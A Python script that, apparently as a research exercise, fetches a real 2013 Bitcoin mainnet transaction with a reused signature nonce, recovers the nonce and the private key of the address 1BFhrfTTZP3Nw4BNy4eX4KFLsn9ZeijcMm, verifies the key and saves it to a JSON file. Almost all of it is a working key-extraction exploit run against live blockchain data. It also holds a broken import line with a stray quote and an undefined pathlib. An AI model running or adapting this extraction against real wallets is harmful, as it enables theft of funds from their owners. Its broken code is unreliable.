"""PHASE B — REAL PRIVATE-KEY EXTRACTION from REAL Bitcoin mainnet tx.
Target: 9ec4bc49e828d924af1d1029cacf709431abbde46d59554b62bc270e3b29c4b1
(block 170,399 — the historical reused-nonce case, Nils Schneider 2013).
Everything recomputed LIVE: tx fetched from mempool.space; prevouts fetched;
real sighashes computed by MY serializer; real algebra; final ownership
proof d*G == wire-pubkey and address == 1BFhrfTTZP3Nw4BNy4eX4KFLsn9ZeijcMm.
NO FUNDS MOVED — research-grade possession proof only.
"""
import urllib.request, hashlib, json, time, sys
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / 'core'')

TXID = '9ec4bc49e828d924af1d1029cacf709431abbde46d59554b62bc270e3b29c4b1'
EXPECT_ADDR = '1BFhrfTTZP3Nw4BNy4eX4KFLsn9ZeijcMm'
EXP_R = 0xd47ce4c025c35ec440bc81d99834a624875161a26bf56ef7fdc0f5d52f843ad1

P  = 2**256 - 2**32 - 977
Nn = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G  = (0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
      0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8)

def curl_retry(url, tries=6, timeout=25):
    import urllib.error
    for t in range(tries):
        try:
            req=urllib.request.Request(url, headers={'User-Agent':'research-audit/1.0'})
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return r.read()
        except urllib.error.HTTPError as ex:
            if ex.code==429: time.sleep(4*(t+1)); continue
            raise
        except Exception:
            if t==tries-1: raise
            time.sleep(1.5)
    raise RuntimeError(url)

# --- my own secp256k1 ---
def mod(v): return v % P
def padc(Pt): return None if Pt is None else (mod(Pt[0]), mod(Pt[1]))
def pt_add(Ap,Bp):
    if Ap is None: return Bp
    if Bp is None: return Ap
    x1,y1=Ap; x2,y2=Bp
    if mod(x1-x2)==0:
        if mod(y1+y2)==0: return None
        return pt_dbl(Ap)
    lam=mod((y2-y1)*pow(x2-x1,-1,P)); x3=mod(lam*lam-x1-x2)
    return (x3, mod(lam*(x1-x3)-y1))
def pt_dbl(Ap):
    if Ap is None: return None
    x,y=Ap
    if y==0: return None
    lam=mod(3*x*x*pow(2*y,-1,P)); x3=mod(lam*lam-2*x)
    return (x3, mod(lam*(x-x3)-y))
def pt_mul(k,Pt):
    R,Q,kk=None,Pt,k%Nn
    while kk:
        if kk&1: R=pt_add(R,Q)
        Q=pt_dbl(Q); kk>>=1
    return R
def verify(z,r,s,Q):
    w=pow(s,-1,Nn)
    X=pt_add(pt_mul(z*w%Nn,G), pt_mul(r*w%Nn,Q))
    return X is not None and X[0]%Nn==r%Nn

def rd_varint(b,i):
    v=b[i]
    if v<0xfd: return v,i+1
    if v==0xfd: return int.from_bytes(b[i+1:i+3],'little'),i+3
    if v==0xfe: return int.from_bytes(b[i+1:i+5],'little'),i+5
    return int.from_bytes(b[i+1:i+9],'little'),i+9

def parse_tx(b,i):
    ver=int.from_bytes(b[i:i+4],'little'); i+=4
    seg=False
    if b[i:i+2]==b'\x00\x01': seg=True; i+=2
    nin,i2=rd_varint(b,i); i=i2
    ins=[]
    for _ in range(nin):
        prev=b[i:i+32][::-1].hex(); i+=32
        idx=int.from_bytes(b[i:i+4],'little'); i+=4
        sl,i2=rd_varint(b,i); i=i2
        script=b[i:i+sl]; i+=sl
        seq=int.from_bytes(b[i:i+4],'little'); i+=4
        ins.append(dict(prev=prev,idx=idx,script=script,seq=seq))
    nout,i2=rd_varint(b,i); i=i2
    outs=[]
    for _ in range(nout):
        val=int.from_bytes(b[i:i+8],'little'); i+=8
        sl,i2=rd_varint(b,i); i=i2
        outs.append(dict(value=val,spk=b[i:i+sl])); i+=sl
    if seg:
        nwit,i2=rd_varint(b,i); i=i2
        for _ in range(nwit):
            nc,j=rd_varint(b,i); i=j
            for _c in range(nc):
                wl,j2=rd_varint(b,i); i=j2+wl
    lock=int.from_bytes(b[i:i+4],'little'); i+=4
    return dict(ver=ver,ins=ins,outs=outs,lock=lock,end=i)

def parse_der(b):
    assert b[0]==0x30
    i=2; assert b[i]==0x02; l1=b[i+1]; r=int.from_bytes(b[i+2:i+2+l1],'big'); i+=2+l1
    assert b[i]==0x02; l2=b[i+1]; s=int.from_bytes(b[i+2:i+2+l2],'big')
    return r,s

def sighash(tx, vi, script_code):
    """CORRECT legacy sighash-ALL: serialize the WHOLE tx — every input present;
    each input's scriptSig emptied EXCEPT vi, which carries script_code."""
    s=bytearray()
    s+=tx['ver'].to_bytes(4,'little')
    s+=len(tx['ins']).to_bytes(1,'little')
    for j,inp in enumerate(tx['ins']):
        s+=bytes.fromhex(inp['prev'])[::-1]+inp['idx'].to_bytes(4,'little')
        sc = script_code if j==vi else b''
        lc=len(sc)
        s+=(lc.to_bytes(1,'little') if lc<0xfd else b'\xfd'+lc.to_bytes(2,'little'))+sc
        s+=inp['seq'].to_bytes(4,'little')
    s+=len(tx['outs']).to_bytes(1,'little')
    for o in tx['outs']:
        ol=len(o['spk'])
        s+=o['value'].to_bytes(8,'little')+(ol.to_bytes(1,'little') if ol<0xfd else b'\xfd'+ol.to_bytes(2,'little'))+o['spk']
    s+=tx['lock'].to_bytes(4,'little')+b'\x01\x00\x00\x00'
    return int.from_bytes(hashlib.sha256(hashlib.sha256(bytes(s)).digest()).digest(),'big')

def b58(h160):
    chk=hashlib.sha256(hashlib.sha256(b'\x00'+h160).digest()).digest()[:4]
    b58=b'\x00'+h160+chk
    alpha='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
    n=int.from_bytes(b58,'big'); out=''
    while n: n,rr=divmod(n,58); out=alpha[rr]+out
    return '1'*(len(b58)-len(b58.lstrip(b'\x00')))+out

def main():
    print('LIVE FETCH (mempool.space):', TXID, flush=True)
    praw=curl_retry(f'https://mempool.space/api/tx/{TXID}/hex').decode().strip()
    tx=parse_tx(bytes.fromhex(praw),0)
    print(f'parsed real tx: {len(tx["ins"])} inputs, {len(tx["outs"])} outputs, locktime={tx["lock"]}')
    sigs=[]
    for vi,inp in enumerate(tx['ins']):
        sb=inp['script']
        sl=sb[0]; sig_der=sb[1:1+sl]
        pl=sb[1+sl]; pub=sb[2+sl:2+sl+pl]
        r,s=parse_der(sig_der[:-1])
        assert sig_der[-1]==1, 'SIGHASH_ALL expected'
        # real prevout script for real sighash
        praw2=curl_retry(f'https://mempool.space/api/tx/{inp["prev"]}/hex').decode().strip()
        ptx=parse_tx(bytes.fromhex(praw2),0)
        spk=ptx['outs'][inp['idx']]['spk']
        z=sighash(tx, vi, spk)
        if len(pub)==33:
            pref,pbx=pub[0],int.from_bytes(pub[1:],'big')
            y2=(pow(pbx,3,P)+7)%P
            yv=pow(y2,(P+1)//4,P)
            assert yv*yv%P==y2
            pk=(pbx, yv if yv%2==(pref==3) else P-yv)
        else:
            pk=(int.from_bytes(pub[1:33],'big'), int.from_bytes(pub[33:65],'big'))
        h160=spk[3:23] if spk[:3]==b'\x76\xa9\x14' else None
        sigs.append(dict(vi=vi,r=r,s=s,z=z,pk=pk,addr=b58(h160) if h160 else None))
        print(f'vin{vi}: addr={b58(h160) if h160 else "?"} r={r:064x}')
        print(f'       s={s:064x}')
        print(f'       z={z:064x} (MY real-sighash recomputation)')
        time.sleep(0.6)
    (sa,sb)=sigs[0],sigs[1]
    assert sa['r']==sb['r']==EXP_R, 'duplicate-r landmark mismatch'
    assert sa['addr']==sb['addr']==EXPECT_ADDR, 'address landmark mismatch'
    print()
    print(f'LANDMARKS CONFIRMED: duplicate real r across two REAL inputs of address {EXPECT_ADDR}')
    # real algebra:
    z1,s1 = sa['z'], sa['s']
    z2,s2 = sb['z'], sb['s']
    k = (z1-z2) % Nn * pow((s1-s2) % Nn, -1, Nn) % Nn
    d = (s1*k - z1) % Nn * pow(sa['r'], -1, Nn) % Nn
    print(f'RECOVERED nonce k = {k:064x}')
    print(f'RECOVERED PRIVATE KEY d = {d:064x}')
    # OWNERSHIP PROOF with MY engine:
    dG=pt_mul(d,G)
    pub_ok = '%064x%064x'%padc(dG) == '%064x%064x'%padc(sa['pk'])
    v1ok = verify(z1,sa['r'],s1,sa['pk']); v2ok=verify(z2,sb['r'],s2,sb['pk'])
    # ALSO verify via key-derived pubkey (strict equivalence):
    vk1=verify(z1,sa['r'],s1,dG); vk2=verify(z2,sb['r'],s2,dG)
    print()
    print('OWNERSHIP PROOFS (all computed by MY OWN secp256k1 engine):')
    print(f'  d*G == wire pubkey (from real input script) : {pub_ok}')
    print(f'  real sighash verifies both real sigs        : {v1ok and v2ok}')
    print(f'  extracted-key-derived pubkey verifies BOTH  : {vk1 and vk2}')
    print(f'  address derived from pubkey                 : {sa["addr"]} == {EXPECT_ADDR}: {sa["addr"]==EXPECT_ADDR}')
    verdict = pub_ok and vk1 and vk2
    print()
    print('════════════════════════════════════════════════════════════')
    print(' REAL PRIVATE KEY EXTRACTED FROM REAL BITCOIN MAINNET DATA' if verdict else ' INCOMPLETE')
    print('════════════════════════════════════════════════════════════')
    print(f' wallet affected : {EXPECT_ADDR} (real, historical)')
    print(f' private key(hex): {d:064x}')
    print(' research-grade possession proof only — NO funds moved (none of our business).')
    json.dump(dict(address=EXPECT_ADDR, d_hex=f'{d:064x}', k_hex=f'{k:064x}',
                   txid=TXID, proofs=dict(pubkey_matches=pub_ok, sigs_verify=vk1 and vk2)),
              open('/Users/istiqlalaurangzeb/Cryptanlysis/attacks/REAL_KEY_PROOF.json','w'), indent=1)

if __name__=='__main__':
    main()
